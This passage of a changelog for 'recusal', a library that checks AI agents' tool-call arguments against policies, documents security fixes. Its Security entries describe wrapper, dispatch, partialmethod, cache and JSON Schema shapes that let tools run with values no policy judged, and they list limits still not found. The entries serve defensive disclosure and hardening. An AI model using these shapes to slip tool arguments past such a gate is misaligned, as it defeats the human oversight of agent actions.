    `if` beside `unevaluatedProperties` or `unevaluatedItems`, under a keyword that
    turns a failure into a pass. `jsonschema` gathers what the other keywords
    evaluated by taking the branch of the `if` on one reading's own answer to the
    condition, and a branch is not a demand that only adds: neither of round nine's
    two readings was a bound there. Its refusal of an `if` that is not decided beside
    such a keyword was made where the `if` keyword is run, and where both readings
    failed at the `unevaluated` keyword first it was not run. So `{"not":
    {"properties": {"k": true}, "unevaluatedProperties": false, "if": {"properties":
    {"k": {"const": 1}}}, "else": {"anyOf": [{"properties": {"b": true, "n": {"type":
    "integer"}}}]}}}` sent `{"k": true, "b": 0, "n": 5.0}`, which `jsonschema` as it
    ships rejects; the same under an outer `if`, under three `not`, resting on two
    patterns, and for `unevaluatedItems`, in 2019-09 and 2020-12. The gate now works
    out what was evaluated itself, keyword for keyword as `jsonschema` 4.26 does, and
    as a bound: where the two readings answer the condition of an `if` differently,
    the reading that is met most counts what either branch evaluated and the others
    only what both did. Arguments an `unevaluated` keyword then forbids are refused
    as not decided, with the `if` named, and are no longer refused whenever such an
    `if` is merely present. The comparison with `jsonschema` gains a family built
    from the mechanism (47,088 calls: 4 conditions, each branch one of 6 or 5, alone
    and under 8 negating positions, 2 drafts), which the general corpus of a review
    of 1.2 million calls did not reach: 245,248 calls now, of which the gate sends
    140,028.
  - Tenth round, stated: `jsonschema` 4.26.0 sorts the items of a list and compares
    neighbours for `uniqueItems`, so `[[true], [1], [true]]` is unique for it although
    an item is there twice, and `{"not": {"uniqueItems": true}}` with that list is
    sent by the gate and rejected by `jsonschema`. The gate is right by the
    specification and is not changed. The page says so, and the comparison is made
    with `jsonschema` as it ships but for that keyword, compared pairwise: every call
    the gate sends is valid for it, and the 104 that `jsonschema` as it ships rejects
    are asserted to hold such a list.
  - Tenth round: two ways a small listed schema held the event loop. Definitions that
    each name the next one twice, through `$ref` and `dependentSchemas`, beside
    `unevaluatedProperties`: `jsonschema` followed each again every time it was named,
    two to the power of the depth (the review measured 125 s for 22 definitions,
    1,796 characters of schema and 13 of arguments, 303 steps). What was evaluated is
    now worked out once for a schema and a value, a step for each subschema gone
    into that nothing else counted: the same call spends 370 steps and reads each
    definition twice for each reading, which a test counts. And a `$ref` of a
    million characters, looked up again for each of 40,000 values, cost a minute
    before the step ceiling refused the call: a `$ref` of more than 1,024 characters
    is now refused when the listing is read. The page no longer lists either as not
    counted; what it lists is reading the listing itself, once.
  - Tenth round: a listing the SDK hands out and does not keep. Its server classes
    return a listing they fetched without storing it when another fetch was published
    first, or when `invalidate_tools_cache()` ran while the fetch was in flight, and
    the gate read the schema the server object keeps (`cached_tools`): the agent was
    handed the new schema and the call was judged, and its defaults written, by the
    old one (reproduced with the SDK's own server class, its page request replaced).
    The gate now reads what was handed out beside what is kept. Where the two differ
    for a tool it lists again when that tool is called and judges by the fresh
    listing, whatever that holds, and where none can be had it refuses the call and
    says the listings differ.
  - Tenth round, smaller, and what round nine's entry did not say. A value under
    `contains`, `unevaluatedProperties` or `unevaluatedItems`, or a member name under
    `propertyNames`, that the gate could not decide was said to be the list or the
    object itself standing under the keyword: the reason now says an item of it, a
    member name of it, or it or a member of it. A 2019-09 `items` that is `true` or
    `false` beside `unevaluatedItems`, which `jsonschema` raises `TypeError` on, is
    refused by name where it was refused as a `TypeError`. The page said "nothing
    hands Python's `re` module a pattern while the gate reads a listing": no pattern
    of the listed schema is, and the metaschema's own fixed pattern for an `$anchor`
    is run on the listed schema's text, which the page now says and a test holds. It
    said the SDK "calls the first listing" of a tool listed twice: the SDK checks a
    call's required parameters against the first listing, and the call carries the
    name alone. And two changes of round nine that its entry did not name: `items`
    with an `allOf` of one empty schema over 40,000 integers, sent before, is
    refused at the step ceiling now, since a subschema that checks nothing is counted
    a step for each value; and an object beside an `if` on a `pattern` and an
    `unevaluatedProperties` was refused by round nine whatever it held, and is now
    refused only where the two branches do not evaluate the same members.
  - Eleventh round: a list no step counted. A call notes each doubt the two readings
    meet, for the reason of a refusal, and an answer that is worked out once kept
    every note it had made and wrote them all into the list again each time it was
    used again. Definitions that each name the next one twice doubled the notes at
    every level: a `not` over 26 of them ending in a `format`, 1,920 characters of
    schema and an argument of one character, made 67,108,866 notes in 169 steps (the
    review measured 4.1 s and a peak of 4.2 GB), and an `if` over 20 of them was
    sent with 2,097,154. One definition of 20,000 doubts named 3,000 times under a
    `not` made 60,000,002 (11 s, and as long for every later call). An answer now
    keeps one note, the kinds of doubt and the last keyword not decided among the
    notes it made, and adds that one when it is used again: the first two calls end
    with 3 and 2 notes and the third with 3, and the steps are what they were. A
    reason reads the kinds of doubt and the keyword, never their number, so no reason
    changes, and no doubt is dropped. Looking for the same fault elsewhere, one more
    collection of a call was found that a reference fills for one step: what the
    keywords of a subschema evaluated, as large as the value. A step is now counted
    for each member or item where such a subschema is gone into (the call of the
    tenth round's bullet above spends 437 steps, where it spent 370).
  - Eleventh round, the page. "The gate judges a call against the listing the agent
    was handed" was not so: it judges by the most recent listing made through the
    server object, and where that differs from what was handed out, by a fresh
    listing, whatever that holds. The page says that, and that two agents on one
    server object share its most recent listing. What is not counted when a listing
    is read is stated with what it grows with. And the tenth round's bullet gave the
    schema of its 125 s case as 1.5 KB: it is 1,796 characters.
  - What 0.2.1 requires. `recusal>=0.16.0` (0.2.0: 0.15.0), the first kernel whose
    `recusal.invocation.detached` does not call itself. And
    `recusal-openai-agents>=0.2.2` (0.2.0: 0.2.0): a hosted approval whose arguments
    do not arrive as JSON text (an object, a list, a number) raised `TypeError` out
    of the approval callback this package installs, found by the ninth round here,
    and 0.2.2 of that package refuses it with a reason.
  - The confirmation pass of the eleventh round compared 2,234,030 calls line by line
    with the code before that round's fix: none differs in what is sent, in what is
    refused or in a reason. It found one cost the page did not state, now stated and
    not changed: the limit of 1,024 characters on a `$ref` bounds its characters, not
    its parts, and `jsonschema` walks a pointer part by part each time it is applied.
    A reference of 190 parts (383 characters) took the check of 30,000 integers from
    0.3 s to 3.2 s for the same 150,012 steps; a reference of 500 parts is refused
    when the listing is read. No step counts that walk.
  - The time tables of the page, and the times in the text around them, are measured
    again on the code of 0.2.1 (commit `8d10538`) with `tools/measure_mcp_cost.py`:
    they were of the code before the eighth round. The longest row of the first
    table is 799 ms (was 837 ms), and the largest call of each shape
    and the steps it spends are unchanged. The page now states the range by where a
    call is made from (`stack`): up to 3.7 times the median.

## [0.16.0] - 2026-11-26

A MINOR release of the kernel under `STABILITY.md`: `recusal.invocation`, the module a
gate uses to read the function a tool call runs, refuses what its walk cannot follow to
the end, and has five new public exception classes for those refusals (`HiddenWrapper`,
`UnreadCache`, `DispatchedAtCallTime`, `PartialMethodSignature` and `BoundArgumentKept`).
Each is under Security below, with the shape that ran a value no policy judged, what is
refused now, and what is still not found. `recusal.invocation.detached` no longer calls
itself, under Fixed. No verdict, decision path, reason string of the frozen kernel or
import path changed. Under `recusal/`, 0.16.0 differs from 0.15.1 in `recusal.invocation`
and the version string.

**This release is stricter.** Some tools that 0.15.1 read are refused by 0.16.0, a few of
them although they run correctly; the entries mark those "Refused although it runs
correctly".
Two shapes that 0.15.0 and 0.15.1 refused with a reason that was not true are accepted.
One limit is stated and not closed, under "Still not found, by design" in the entry for
review rounds nine to fifteen.

The adapter changes listed under Security are in the repository and are not released
here: each adapter is a separate distribution on PyPI under its own version and tag, and
none is part of the `recusal` wheel. The same holds for the draft LlamaIndex adapter and
the documentation under Added.

### Added

- **A draft adapter for LlamaIndex, in the tree and not released.**
  `adapters/drafts/llamaindex` gates an explicit
  local `FunctionTool`: `gated_tool` returns a wrapper whose `call` and `acall` judge the
  named arguments, defaults included, before the function runs. Its README says what it
  does not cover. Its tests run on every pull request with `llama-index-core==0.14.25`
  installed from a hash lock, on Python 3.10 and 3.12. It is not on PyPI and no release
  workflow offers it; `adapters/drafts/README.md` says what
  a draft is and what takes one to a released adapter. Thanks to @Varma0604 for the
  work (#311).
- **Every adapter's wheel is checked on its minimum Python.** For all eight adapter
  packages, CI builds the wheel once and installs those same files on Python 3.12 and on
  the package's declared minimum, read from `pyproject.toml`; both environments run the
  smoke test, `pip check` and the installed-package type check, with the companion wheel
  a package depends on. One test holds every adapter's job to that, and to a hash lock
  resolved for its minimum. Thanks to @hananbahi527 for the work (#320, which completes
  #262 after #310).
- **A command line reference, [`docs/CLI.md`](docs/CLI.md).** One table per command,
  built from what `--help` prints; four flags had been in no document (`init --dir`,
  `init --writable-root`, `doctor --dir`, `verdict --lenient`). A test reads the parser
  and fails if a flag has no row (#166).
- **The README lists every input of the GitHub Action**, `lenient` among them, and a test
  requires a row for each input `action.yml` declares (#167).
- **The Python examples in `docs/EVIDENCE.md` and `docs/MCP.md` are checked** for
  syntax and for imports that exist, as those in `EXTENDING.md` and `HOWTO.md` already
  were (#165).

### Fixed

- **Kernel: `recusal.invocation.detached` no longer calls itself.** It made the copy a
  policy may write to by calling itself once for every value, and two things followed
  from that. Data nested deeper than the stack had room for raised `RecursionError`,
  which is not the `TypeError` a gate turns into a refusal, at a depth that moved with
  the caller's own: a few hundred levels from the top of a stack, fewer from a deep
  application stack, none at all from the bottom of one. And what a copy cost moved
  with where it was called from. Measured on Python 3.12, one copy from each of 144
  depths of the caller's stack: 300,000 integers in one list took 18 ms from most
  depths and 558 ms from two of them; 60,000 small objects took 85 to 424 ms; a million
  characters of empty objects 60 lists down took 303 to 956 ms. (Python 3.12 keeps
  frames in blocks, and a function that calls itself for every value pays for a block
  on each call that falls across the end of one. The same runs on 3.9 and 3.14 moved
  by 1.1 to 1.3 times.) It now keeps its place in each list and object it is copying
  and calls no function written in Python for a value (but the comparison a value's
  own metaclass defines, as before; see round nine below). The same three copies take 12
  to 24 ms, 79 to 102 ms and 146 to 165 ms, and a copy runs from the bottom of the
  stack, whatever the depth of the data.
  - *The same answers.* Every value is tested as before and in the same order, so the
    copy is the same, each `TypeError` has the same message, and the first refusal met
    is the same one: depth first, in the order of the members, with every key of an
    object looked at before any of its members is copied. A list or object reachable
    twice is copied at each place, a cycle is refused, and `ancestors` is read as it
    was. Compared with the version that called itself on generated data (values and
    keys that are not data, shared and cyclic containers, nesting to 400 levels) and
    on the edges (the order of errors, every kind of thing a caller could hand as
    `ancestors`, values whose class answers for another): no difference on Python 3.9
    to 3.15, 3.14 free-threaded included.
  - *The one difference.* Data nested deeper than the old version could follow is
    copied, where `RecursionError` was raised. A caller that counted on that error to
    stop deeply nested data has to bound the depth itself; `json_data` refuses beyond
    64 levels. What is done with the copy afterwards can still run out of stack:
    `recusal.authorization.fingerprint` calls itself for every value, as before.
    One adapter is such a caller (review round nine): `recusal-pydantic-ai`'s plain
    `RecusalGate`, for a tool annotated `list`, `dict`, `Any` or `dict[str, Any]` whose
    arguments reach the gate as a Python dict. Beside 0.15.1 it ran such arguments at
    500 levels of nesting and refused them at 1,000 ("arguments cannot be detached
    for judging (RecursionError)"). Beside this kernel, at 1,000, 10,000 and 100,000
    levels, the policy is called with them, is shown data equal to what the tool
    receives, and the tool runs if the policy allows; a policy that walks the data
    fails closed if it runs out of stack. The audited gate runs them at 400 levels and
    refuses at 500, beside both kernels, because the fingerprint cannot be made. No
    call ran without its policy being called. Arguments that arrive as JSON text ran
    at 150 levels and were stopped at 200 by that framework's own parser. Measured on
    Python 3.12.

### Security

- **Kernel: `recusal.invocation` refuses a wrapper that holds a second `functools.wraps`
  wrapper of the same function.** `reached_parameters` follows a wrapper to what it calls
  through `__wrapped__`. A decorator that applies another wrapper inside itself calls the
  result, held only in its closure, while `functools.wraps` sets its `__wrapped__` to the
  undecorated function, so the wrapper in between was never read. That wrapper could keep
  an argument for itself (`guarded(*args, timeout=30, **kwargs)`: the policy judged
  `timeout=5` and the function ran with its own default) or fill a default of its own
  (`force=True`) with no policy judging it. The walk now raises the new public
  `recusal.invocation.HiddenWrapper`, a subclass of `ValueError`, and
  `unsupported_signature`, which uses the same walk, returns its reason. A gate that
  already refuses on a `ValueError` or any exception from the walk refuses these without a
  change. Nothing that 0.15.0 refused is now accepted. The check is exact: it refuses one
  shape it can read with certainty, runs nothing, and leaves the rest as stated limits.
  - *What is looked at.* A callable on the way that names a `__wrapped__` holds what is in
    its closure cells and the module globals its code names (a plain function) or its
    instance attributes (any other callable, as a class-based decorator). The globals are
    those the code object lists (`co_names`, with those of every function, lambda and
    comprehension defined inside it), each looked up in the function's own `__globals__`
    when that is exactly a `dict`, which is the lookup the function's own code makes each
    time it reads that global; a name the code uses only as an attribute and that is also
    a global is read too, and builtins are not. So a
    wrapper written beside the function it wraps, which calls a second wrapper or a
    single-dispatch function of that same function by its global name, is refused like
    one that holds it in a closure. A helper, a logger or a formatter the wrapper calls,
    and a wrapper, a `functools.partial` or a dispatcher of another function, are not
    refused: nothing held counts unless it reaches a callable the walk read. A held value is followed only if it is of a closed set of
    types CPython itself builds: a plain function, a bound method, `functools.partial`,
    `staticmethod`, `classmethod`, and the `functools.lru_cache` wrapper. What it passes a
    call on to (a function's or an `lru_cache` wrapper's own `__wrapped__`; a method's,
    `partial`'s, `staticmethod`'s or `classmethod`'s function) is followed link by link
    through that same set, until a link is, by identity, a callable the walk read: any
    callable this walk took the parameters of (the tool, everything a `__wrapped__` on the
    way named, a callable object's `__call__`), or the function of a method or a
    `functools.partial` it took them through.
  - *What is refused.* Each plain function passed on that way is a wrapper the walk never
    read. It is judged by the same rule, and the same code, as a wrapper the walk does
    read: refused when it takes a name the tool does not declare, or, being a wrapper that
    passes `*args` or `**kwargs` on, keeps a name another callable on the way takes too.
    The reason names the parameter, as it does for a wrapper the walk reads. A receiver is
    not a parameter of its own: when the tool is a bound method (or a `classmethod`, or a
    `functools.partial` that binds positional arguments), a wrapper its decorator holds is
    passed the same receiver, so its first positional parameter is left out, whatever it is
    called, exactly as it is for the level the walk reads. Every argument bound on the way
    is counted: one for each method, and each positional argument of each
    `functools.partial`, on the walk and along what is held (for a subclass of
    `functools.partial` on the walk too, through the accessor of the type itself, so a
    property of the subclass is not read for it). So the parameters of a wrapper
    get the same verdict, for the same reason, held inside a decorator and applied
    directly, with one exception: under a tool that is a `functools.partial` binding a
    keyword (`partial(tool, limit=3)`), a held wrapper that takes that name and `*args`
    but no `**kwargs` is refused, while the same wrapper applied directly is accepted,
    because `inspect.signature` of such a partial no longer shows the `*args` (the call
    fails either way). Only its parameters: applied directly, a wrapper can also be refused for
    something a held one is not read for, a declared `__signature__` (a tracing decorator
    that declares one and takes an extra parameter is refused directly for the signature
    and, held, for the parameter). Two ways are refused as they stand, with the reason "a
    wrapper holds another wrapper of the function it wraps, which the walk does not
    follow": one through a single-dispatch function, or the function a single-dispatch
    method hands out, that can run more than its base, and one still going at its 32nd
    link (a held wrapper up to 31 links from a callable the walk read is judged; one
    further is refused).
  - *What is not.* A decorator that holds the function it wraps, configuration and
    helpers; a second wrapper that only passes `(*args, **kwargs)` on, `functools.lru_cache`
    included; one that copies the tool's own parameters, as signature-preserving decorators
    generate; and everything under "not found" below.
  - *What a library user will see.* A class-based decorator that keeps an extra entry
    point on the decorator object is refused when that entry point is a wrapper with a
    parameter of its own (`self.with_retry = retry(self.__call__)`,
    `self.batch = batched(self.function)`), although the tool call never goes through it:
    the kernel cannot know which attribute `__call__` uses. Keep such helpers off the
    decorator object (a module-level function, a method), or build them on demand.
  - *Nothing held is run.* A function can hold anything (a lazy proxy that connects when
    touched, a remote stub that answers every attribute). A held value's type is read with
    `type()`. If it is not exactly one of the closed set, nothing else of it is read. If it
    is, it is read only through what that type itself defines in C: its accessors, and for
    a plain function its `__code__`, its `__closure__` and the contents of its cells,
    which no class can stand in for. No attribute an application could answer is looked
    up on a held value, no descriptor its class declares is called, and values are
    compared by identity only. A dictionary that is read (a function's `__dict__`, an instance's, a
    class's) is listed in one call into C, so another thread changing it cannot change it
    halfway through, and no key is looked up in it: a key is compared only when it is
    exactly a `str`, so no key's `__hash__` or `__eq__` runs. On Python 3.9 to 3.11 that
    call is not one step: it makes a tuple for each item, a collection can start at any
    of them, and a finalizer or weak-reference callback the collection runs can change
    the size of the dictionary being listed, which then raises `RuntimeError`. The
    listing is made again, up to eight times, and a dictionary that changed at every one
    is not read: the walk raises `ValueError`, which a gate turns into a refusal. From
    3.12 a collection does not start inside the call. One dictionary is read by lookup
    and not by listing, the module globals a wrapper names: every name looked up is
    exactly a `str`, as is every key of an ordinary module, and the lookup then runs no
    code but the dictionary's own; a key that is not exactly a `str` is compared, by its
    own `__eq__`, only if it hashes as one of the names looked up, as it is each time
    the wrapper itself reads that global.
  - *Not found, by design.* A second wrapper that does not itself name what it wraps as
    `__wrapped__`: a plain inner function, a lambda, a helper, a callable object, a bound
    method of an object that holds the function. One that is, or is held by, an object of
    any type outside the closed set: a callable object, a proxy (lazy proxies, wrapt), a
    wrapper a C extension builds, a subclass of a type of the closed set. One whose way
    to the function it wraps passes THROUGH such an object: a second wrapper reached
    through a proxy, as a method a `wrapt` decorator binds. One held anywhere
    but where a callable on the way that names a `__wrapped__` holds things (its closure
    cells and named module globals if it is a plain function; its instance attributes and
    the closure cells and named module globals of its class's `__call__` if it is any
    other callable): one held by a callable on the way that names nothing as
    `__wrapped__`, a class attribute, a slot, a container (in a global too), a function's
    own attribute (`tool.aio`), a global of another module reached through an attribute
    (`helpers.guarded`), a global of a function whose `__globals__` is not exactly a
    `dict`. A class-based decorator whose own method keeps the argument. A wrapper
    that names nothing as `__wrapped__` (one that copies the signature by hand). An
    argument taken in a body alone (`kwargs.pop`), which no signature shows. The arguments
    a `functools.partial` binds. Anything held behind an object that passes for a
    `functools.partial` only because another class was put in `functools` after the first
    walk: its bound arguments are not known. A held wrapper that cannot take the bound arguments at all
    (fewer positional parameters than the arguments bound on the way) and has no parameter
    of its own: the call fails when it is made. And everything, in a process where
    `functools` is not a plain module, or its `partial` or its `lru_cache` wrapper is not
    the type C code defines, when the first walk is made: both checks are then off and the
    walk is what it was in 0.15.0.
  - *Nothing at import.* Importing `recusal.invocation` reads nothing of `functools` that
    0.15.0 did not read, runs no code that stands there and raises nothing that
    importing 0.15.0 does not raise, whatever a process put in `functools`, in
    `sys.modules` or in the audit hooks first, with one exception: a `KeyboardInterrupt`
    raised while one of the two modules below is imported is passed on. It does
    import two modules 0.15.0 did not, `gc` and `weakref`, as any import is made (a
    finder or an audit hook the process installed is asked, and `weakref` is run if
    nothing imported it before), each inside a guard: where the process refuses one
    (None in `sys.modules`, a hook that raises, whatever it raises but an interrupt from
    the keyboard), the module is imported all the same, without it, and reads as 0.15.0
    does where it would have used it. Nothing is imported at a walk. What the
    checks read with is found at the first walk, from the standard library's own objects,
    each identified before it is used (a plain module, types C code defines, functions
    compiled from the standard library's own file) and none of them called. What the first
    walk finds stands for the process: threads that make their first walk at once settle
    on one finding, and a `functools` that is patched when the first walk is made and
    restored afterwards leaves the checks as that walk found them. Reading the
    names of a held function's closure cells reads its code object, which raises the
    `object.__getattr__` audit event for `__code__`, as reading a signature does.
  - *New in the signature.* `reached_parameters(func, skip=())` takes the names the
    framework injects, as `unsupported_signature` does, so that a held wrapper is judged
    with them too.
- **Kernel: `recusal.invocation` refuses a function chosen at call time by the type of an
  argument.** A `functools.singledispatch` function names its base implementation as
  `__wrapped__`, so `reached_parameters` read the base only. An implementation registered
  for a type runs in its place when the first argument is of that type, and a default of
  its own (`skip_review=True`) ran with no policy judging it. The walk now raises the new
  public `recusal.invocation.DispatchedAtCallTime`, a subclass of `ValueError`, and
  `unsupported_signature` returns the reason "the function that runs is chosen at call
  time by the type of an argument, which the walk cannot read". Nothing that 0.15.0
  refused is now accepted.
  - *What is refused.* A callable on the way that is the function `functools.singledispatch`
    itself returned, known exactly: a plain function whose code object is that of the
    `wrapper` defined inside `functools.singledispatch`. Its real registry, the plain
    `dict` in the closure of its `dispatch` function, must be `{object: base}`, where the
    key is `object` and the entry is the function it names as `__wrapped__`, both by
    identity. So a registered implementation is refused, and so is `register(object, ...)`,
    which replaces the base and leaves the one key. The callable a
    `functools.singledispatchmethod` hands out at each access is known the same exact way
    and held to the same rule. Where it keeps the way to its registry differs by Python
    and is read from the code of `singledispatchmethod.__get__` at the first walk, without
    building or calling anything: a closure cell holding the descriptor (3.9 to 3.12), a closure
    cell holding the `dispatch` function (3.13), an instance attribute holding the
    descriptor (3.14 and 3.15, where what is handed out is an object). Run on 3.9 to 3.15,
    3.14 free-threaded included. A wrapper that names the base function and calls a
    dispatcher held in its closure is refused as a `HiddenWrapper`; so is one that holds
    the function a registered single-dispatch method handed out, on 3.9 to 3.13.
  - *What is not.* A single-dispatch function or method with only its base implementation,
    which is walked as before. A wrapper of one: `functools.update_wrapper` copies
    `registry`, `dispatch` and `register` onto every wrapper of a dispatcher, so those
    attributes identify nothing and are not read; the dispatcher itself is judged when the
    walk reaches it. A callable that merely holds a dispatcher, or whose class has a
    single-dispatch method beside the one called.
  - *Nothing is run.* `dispatch` is never called. The registry is read only when the
    closure holds a plain `dict`, listed in one call as every dictionary above is;
    anything else there is refused, unread.
  - *Not found, by design.* A dispatch written by hand in a function's body; a dispatcher
    another library builds; an implementation registered after a gate has read the tool; a
    dispatcher reached through a wrapper or a helper that names nothing as `__wrapped__`;
    a dispatcher whose closure was rewritten by hand. A registered single-dispatch method
    that a wrapper holds, on Python 3.14 and later, where what is handed out is an object
    outside the closed set. A process in which `functools.singledispatch` was wrapped or
    replaced before the first walk: none of that code is run and the dispatcher's code is
    then not identified, so this whole check is off there (it refuses nothing, and a
    base-only single-dispatch method is walked as before); a `functools.singledispatchmethod`
    that was replaced, or whose `__get__` was patched (on 3.14 and later also the class it
    hands out, or that class's `__init__` or `__call__`), turns off the method half only.
    A dispatcher built by a `functools` reloaded (`importlib.reload`) after the first walk:
    the dispatcher is known by the code object of the standard library's function as it
    stood then, and a reload compiles new ones. And a Python that builds
    `functools.singledispatch` another way than 3.9 to 3.15 do (a test fails there first).
- **Kernel: `recusal.invocation` refuses a `functools.partialmethod` that shows
  parameters not its own.** Found by review round twelve of `recusal-pydantic-ai`, and
  closed in the kernel so that every gate that uses the walk gets it.
  `functools.partialmethod(f, ...)` over a callable that does not bind as a method (a
  callable object, a class-based decorator's instance; a plain function too, when the
  method is taken from the class) hands out a method of a function `functools` builds.
  That function calls `f` from its closure, names nothing as `__wrapped__`, and carries
  a mark (`_partialmethod` up to Python 3.12, `__partialmethod__` from 3.13) that
  `inspect.signature` reads in place of its own parameters: it shows the parameters of
  `f` less what is bound. So `reached_parameters` read one level that was no callable's
  own and nothing of `f`: not its `__call__`, not a wrapper under it, not a default any
  of them fills. A policy judged `table='orders'` and the object ran with the bound
  `'customers'`; a wrapper under a class-based decorator ran `table='archive'` from a
  default no policy saw. The walk now raises the new public
  `recusal.invocation.PartialMethodSignature`, a subclass of `TypeError`, which every
  gate that refuses on a failure of the walk already refuses. Its message names the
  cause and what to do: register a plain function that calls it, or put the
  `partialmethod` over a plain function. `unsupported_signature` returns that message,
  and asks for it before it looks at the parameters: the one such tool it accepted was
  a `partialmethod` that leaves no parameter to judge, and one that leaves a parameter
  was refused as "`limit` is not annotated with a supported data type", which was about
  a signature that is not the tool's own (the function `functools` builds carries no
  annotations). Every other reason is given in the order it was. Nothing that 0.15.0
  refused is now accepted.
  - *What is refused.* A callable that `inspect.signature` would read as a
    `functools.partialmethod`: one that shows, under either name (both are looked for on
    every Python), an instance of `functools.partialmethod`. It is looked for wherever
    `inspect.signature` looks: on the callable, on a method's function, on a
    `functools.partial`'s function and on a callable object's `__call__`.
    `functools.update_wrapper` copies the mark onto every wrapper of such a method
    (`functools.wraps`, `functools.lru_cache`, a class-based decorator), and
    `inspect.signature` then shows the partialmethod's parameters in place of that
    wrapper's own, so those are refused too.
  - *What is not.* A `functools.partialmethod` over a plain function, a `classmethod` or
    a `staticmethod`, read from an instance: that is a `functools.partial` of the bound
    function, it carries no mark, and it is walked as before. An attribute of one of the
    two names that is not a `functools.partialmethod`: `inspect.signature` does not read
    it, and neither does the walk.
  - *Nothing is prepared and nothing is run.* The test is the one `inspect.signature`
    makes, an attribute lookup on a callable of the walk and an `isinstance`, made only
    for a callable that shows something under one of the two names, and only while
    `functools.partialmethod` is a plain class (its type is exactly `type`, as the
    standard library's is). It needs none of what the first walk prepares, and holds
    where the two checks above are off. Where something else stands in `functools` under
    that name (a tracing function, a class with a metaclass of its own), or nothing does,
    the check asks nothing and refuses nothing: a callable without a mark is read as
    0.15.0 reads it, and one with a mark is left to `inspect.signature`, as in 0.15.0.
  - *Not found, by design.* A partial application written by hand, and a callable that
    reaches such a method through a helper that names nothing as `__wrapped__` and does
    not carry the mark.
  - Run on Python 3.9 to 3.15, 3.14 free-threaded included.
- **Kernel: four more shapes the walk read wrongly are refused, found by review round
  six.** Each was accepted by 0.15.0 too, and each ran a value no policy judged. Nothing
  that 0.15.0 refused is now accepted.
  - *A `__wrapped__` carried by a `functools.partial`.* A decorator written as
    `functools.wraps(f)(functools.partial(helper, f))` shows the signature of `f`, and
    the walk followed the partial's function (the helper) and never the name the partial
    itself carries: a wrapper under it with a parameter of its own was not read (judged
    `limit=5`, ran `limit=10`). The walk now follows that name like any other
    `__wrapped__`, so what is under it gets the verdict it would get under a nested
    function. The decorator alone, over a plain function, is read and accepted.
  - *A `functools.lru_cache` wrapper that names one function and calls another.*
    `@functools.wraps(f)` above `@functools.lru_cache` above a wrapper (or
    `functools.update_wrapper(cached, f)`) overwrites the cache's `__wrapped__` with `f`;
    the walk read the cache as `f`, and the wrapper the cache really calls is held only
    in C. `gc.get_referents` lists what a cache refers to from the wrapper's own C type,
    without looking up an attribute or calling anything the application wrote, and in a
    fixed order: on Python 3.10 to 3.15 the wrapper's type, then for each entry of a
    bounded cache its key, its result and the entry's type, then the cache's dictionary,
    the function, an `object()`, the entry type, the `CacheInfo` class and the wrapper's
    own `__dict__`; on 3.9 the entries' keys and results, then the function, the cache's
    dictionary, `CacheInfo` and the `__dict__`. So the function is the fifth from the
    end (the fourth on 3.9) and is never one of the cached keys and results, which all
    come before the cache's dictionary; `tests/test_invocation.py` holds each of the
    eight interpreters to that layout, for unbounded, bounded, typed and zero-size
    caches, empty and used, with functions among the cached keys and results. The walk
    picks the function out by its place and READS it as what the cache calls: a caching
    decorator whose wrapper only passes its arguments on is accepted, and one whose
    wrapper has a parameter of its own gets the refusal that wrapper gets without the
    cache, naming the parameter. What that wrapper holds (a second wrapper in its
    closure) and what it is (a single-dispatch function) is judged as for a wrapper that
    names the function itself, and a cache a wrapper holds is read the same way. On a
    method the same: a method over such a cache is read as what the cache calls, with
    the object bound, whether that is a plain function, a `functools.partial`, a
    callable object or a second cache named again (until review round seven it was read
    by the name unless the cache called a plain function). A cache on the function
    itself is read as before. Where the list is not laid out either
    way, the cache is refused, whatever is listed and a cache on the function itself
    included (no supported interpreter lays it out another way, and a test holds each
    to that), with the new public `recusal.invocation.UnreadCache`, a subclass of
    `HiddenWrapper` ("a `functools.lru_cache` wrapper names one function as
    `__wrapped__` and calls another, which cannot be told from what the cache refers to;
    apply the cache to the function itself, or call the cached function from a plain
    function and register that one"). *Not found, by design:* all of it where `gc`
    could not be imported, is not the interpreter's own module at the first walk, or has
    anything under `get_referents` but its own built-in function of that name (another
    function of `gc` put there would list something else); where the listing raises (an
    audit hook on `gc.get_referents`, whatever it raises but an interrupt from the
    keyboard); where the checks are off; and for an instance of a subclass of the cache
    type, which only Python 3.9 lets a class be: the cache is then read by its name, as
    in 0.15.0. A hook that stops the listing is not passed on, because 0.15.0 asked no
    such question and reads every such tool; a `BaseException` a hook raises at any
    other read of the walk is passed on, as in 0.15.0. What a cache calls cannot change,
    so it is told once per cache and kept for the next walk: a full cache of 100,000
    entries is listed once (about 5 milliseconds on 3.12) and not on every call. It is
    kept in a plain `dict` under the cache's `id()`, beside a weak reference to the
    cache that tells it from a later object at the same address, and holds the function
    weakly too: neither lives longer for it, no code written in Python runs to read or
    write it (no `weakref.WeakKeyDictionary`, no callback), and where `weakref` could
    not be imported or its `ref` is not the interpreter's own weak reference type
    nothing is kept (that type is known as the one C code defines whose own dictionary
    lays out `__callback__` as a member; a class written in Python, or another
    built-in type under the name, is not used). Two costs remain, stated. The FIRST
    walk of each cache lists it, and on a free-threaded build a listing stops every
    thread: review round eight measured, on 3.14 free-threaded, 16 threads that each
    walk a new cache named again at 570 walks a second where 0.15.0, which lists
    nothing, made 103,061 (a cache walked before: 85,186 against 113,458). And an entry
    whose object is gone is dropped only at the next sweep, when the dictionary has
    reached twice the entries that were live at the last one (256 at least): the same
    round measured, on 3.12, 100,000 such caches alive and walked at 35.6 MiB, and
    dropped at once their entries at 29.3 MiB (about 300 bytes each) until 12,116 more
    objects had been walked. One reading is
    kept as 0.15.0 made it, so that nothing it refused is now accepted: a method over a
    cache NAMED for something that is not a plain function (a cache of a cache) is read
    by the names alone, without the object bound, which refuses it for the method's
    `self` though such a call runs clean. The wrapper a cache of that kind calls is read
    all the same, as a callable of its own.
  - *What the `__call__` of a class-based decorator holds.* The instance attributes of a
    callable object that names a `__wrapped__` were read; the closure cells of its
    class's `__call__`, and the module globals that method names, were not. A class
    written inside the decorator, whose `__call__` calls a second wrapper the decorator
    built, is now refused like the same decorator written as a function, and so is a
    class at module level whose `__call__` names the wrapper as a global (listed as not
    found until now).
  - *A bound argument a wrapper takes under another name.* The walk binds the object of
    a method, and the positional arguments of a `functools.partial`, to what the function
    names as `__wrapped__`, as if the wrapper handed them on. A method that delegates to
    a free function under `functools.wraps` of it
    (`def search(self, *args, **kwargs): return search(*args, **kwargs)`) keeps the
    object: the free function ran with its first parameter at its default, which the
    signature the tool shows no longer had. And every argument bound after a kept one
    fills the parameter before its own: under `functools.partial(tools.search, "acme")`
    the bound `"acme"` filled the first parameter of the free function and its SECOND
    ran at its default (review round eight: declared `(limit=10)`, judged
